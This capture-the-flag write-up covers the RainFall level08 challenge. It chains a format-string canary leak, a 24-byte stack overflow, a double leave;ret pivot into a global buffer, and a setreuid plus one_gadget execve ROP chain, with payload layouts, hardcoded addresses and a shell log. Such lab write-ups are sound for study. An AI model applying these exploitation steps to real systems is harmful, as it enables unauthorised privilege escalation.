# RainFall level08 — `maelcum` (canary leak + stack pivot + one_gadget)

- **Goal**: As `level08`, obtain `/home/flag08/.pass` (uid 1025).
- **Flag**: `l3w1pdvtlapo1nmo8uttd1m0pen4iiuk`
- **Two vulnerabilities**: format string in `relay_status` (canary leak) + fixed-size-overrun `read` overflow in `relay_data`.
- **Technique**: leak canary → 24B overflow → **double `leave;ret` stack pivot** (global `relay_buf`) → `setreuid` + **one_gadget execve**.

---

## 1. Protections

| Protection | State | Response |
| --- | --- | --- |
| Stack Canary | Enabled | leak, then re-insert |
| NX | Enabled | ROP |
| PIE | Disabled | binary gadget (`leave;ret`) / `relay_buf` fixed |
| CET | Not enforced | ret-based ROP works |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

Flow: `main → relay_status(format) → relay_data(overflow) → print_routes`.

---

## 2. The Two Vulnerabilities

**A. Format string** — `printf(buf)` on a `read`-filled buf. Canary at **`%17$p`**.
(`sub rsp,0x60`, buf=`rbp-0x50` → buf starts at `%8$`, canary `rbp-0x8` is 9 slots later → `%17$p`.)

**B. Fixed-size overrun read**:
```nasm
sub rsp, 0x40 ; lea rax,[rbp-0x30] ; mov edx,0x40 ; call read  ; 64B into a 40B buffer
leave ; ret                                                     ; the pivot core
```
buffer (`rbp-0x30`)→canary (`rbp-0x8`) = 40B but `read` takes 64B → the extra 24B overwrite canary+rbp+ret.
> Both inputs come via `read()` → **no bad-byte (0x0a/0x00) constraint**.

64B overflow layout:
```
offset  0 : "RELAY:<len>" + 'A' padding → 40B (passes strncmp, len parsed by strtoul)
offset 40 : leaked canary (8)
offset 48 : relay_buf address 0x404200  (→ saved rbp)
offset 56 : leave;ret gadget address    (→ return address)
```

### Stack diagram — frame of `relay_data` (the 64B read reaches 24B past the buffer)

```
 high addr ┌──────────────────────────────┐
  off 56   │ return address       (8)      │ ◄── p64(leave;ret)   → starts the pivot
  off 48   │ saved RBP            (8)      │ ◄── p64(relay_buf)   → becomes RSP after pivot
  off 40   │ stack canary         (8)      │ ◄── p64(canary)      ← leaked via printf %17$p
           ├──────────────────────────────┤
  off 0    │ buf "RELAY:<len>"+pad  (40)   │ ◄── strncmp passes; strtoul reads <len>
 low addr  └──────────────────────────────┘    read(…,0x40) ▲  (only the top 24B matter)

first = b"RELAY:<len>".ljust(40,b"A") + p64(canary) + p64(relay_buf) + p64(leave_ret)
```

`relay_data` then parses `RELAY:<len>` and does `read(0, relay_buf, len)` — loading the **second input into the global buffer**, the actual ROP store.

---

## 3. Core technique — double `leave;ret` stack pivot

24B is too small for a ROP chain, so **pivot to the global `relay_buf` (512B)**.
1. **First `leave;ret`** (function epilogue): `pop rbp` loads the injected `relay_buf` into rbp, `ret` goes to a second `leave;ret`.
2. **Second `leave;ret`**: `mov rsp,rbp` **pivots RSP to relay_buf**, `pop rbp` eats a dummy, `ret` goes to the first gadget at `relay_buf+8`.

> Why "double": `leave`'s `pop rbp` changes **only rbp**. Moving RSP needs another `mov rsp,rbp`.

```
second_stage = p64(0)  +  ROP chain     # dummy(→rbp) + execution starts at relay_buf+8
```

### Diagram — double `leave;ret` pivot into `relay_buf` (.bss)

The saved-RBP slot holds `&relay_buf` and the return slot holds a `leave;ret`, so the
epilogue walks RSP out of the tiny 24B frame into the 512B global buffer, where the
real chain was pre-loaded by the `read(0, relay_buf, len)` second input.

```
   relay_buf (.bss @ 0x404200)        ┌───────────────────────────┐ ◄── RSP after the pivot
      +0x00 │ dummy  p64(0)            │ ◄── eaten by the 2nd leave's `pop rbp`
      +0x08 │ setreuid(1025,1025)      │ ◄── ROP chain starts here
      +...  │ pop rbx;0 / pop r12;0    │     (one_gadget constraints: rbx=0, r12=0)
      +...  │ pop rbp; relay_buf+0x100 │     (rbp must be writable)
      +...  │ one_gadget execve(/bin/sh)│
            └───────────────────────────┘

 1st leave;ret :  pop rbp → rbp = &relay_buf ;  ret → 2nd leave;ret
 2nd leave;ret :  mov rsp,rbp → RSP = &relay_buf ;  pop rbp (dummy) ;  ret → relay_buf+8
```

`system()` can't run on this tiny `.bss` stack (`posix_spawn` underflows it), so the
chain finishes with a `one_gadget` `execve` instead.

---

## 4. ROP Chain — `setreuid` + one_gadget execve

```
setreuid(1025, 1025)
pop rbx ; 0        ; one_gadget constraint: rbx == NULL
pop r12 ; 0        ; one_gadget constraint: r12 == NULL (envp)
pop rbp ; 0x404300 ; one_gadget constraint: rbp-0x48 writable (inside relay_buf)
→ libc+0xef58e : execve("/bin/sh", rbp-0x50, r12)
```
All libc addresses are **hardcoded** (ASLR off): `pop rdi/rsi/rbx/r12/rbp`, `setreuid`=`0x7ffff7d27330`, one_gadget=`libc+0xef58e`. Since the binary is non-PIE, `leave;ret` and `relay_buf` are read from it (fixed). Delivery is **pwntools + SSH, single-shot**: leak the canary, place the chain in `relay_buf` via the `RELAY:<len>` read, pivot, then `cat` the flag.

> **Why execve/one_gadget?**
> - **`system` crashes on the .bss pivot stack**: `do_system`→`posix_spawn` uses a lot of stack and underflows in the small .bss. → When pivoting to a global buffer, **use a low-stack call like execve**.
> - **glibc 2.39 has no `pop rdx` gadget** → can't set execve's `rdx=0` → use **one_gadget** to drop the register-setup burden. (But posix_spawn-family one_gadgets `0x583ec/0x583f3` share system's stack problem → pick the execve one `0xef58e`.)
> - **one_gadget `--raw` offsets are decimal.** Parsing with `int(off,16)` jumps outside libc and dies → parse as decimal + sanity-check the libc range.

---

## 5. Full attack chain

```
%17$p                      leak: canary (random per run)
RELAY:104 (40B) + canary + &relay_buf(→rbp) + leave;ret(→ret)   64B read BOF
double leave;ret           pivot RSP to relay_buf(.bss)
ROP in relay_buf:
  setreuid(1025,1025)
  rbx=0; r12=0; rbp=0x404300
  → 0xef58e execve("/bin/sh", rbp-0x50, r12)
cat /home/flag08/.pass
```

**Result:**
```
[MAELCUM] Ready for 104 bytes: ===SHELL===
uid=1025(flag08) gid=1011(level08) ...
l3w1pdvtlapo1nmo8uttd1m0pen4iiuk
===DONE===
```

---

## 6. Likely Q&A

- **Why pivot?** → The overflow is only 24B, too small for the ROP chain → pivot to global `relay_buf`.
- **Why double leave;ret?** → `leave`'s `pop rbp` only changes rbp → need another `mov rsp,rbp` to move RSP.
- **Why execve, not system?** → system/posix_spawn use lots of stack and crash in .bss; execve is safe.
- **execve without pop rdx?** → Use one_gadget (only rbx/r12/rbp controlled).

## References
- one_gadget: https://github.com/david942j/one_gadget
- stack pivot: https://ir0nstone.gitbook.io/notes/binexp/stack/return-oriented-programming

> **Fact-check**: canary (`%17$p`), offsets, libc/one_gadget addresses, flag08 uid (1025) — measured on this machine (ASLR off, glibc 2.39).
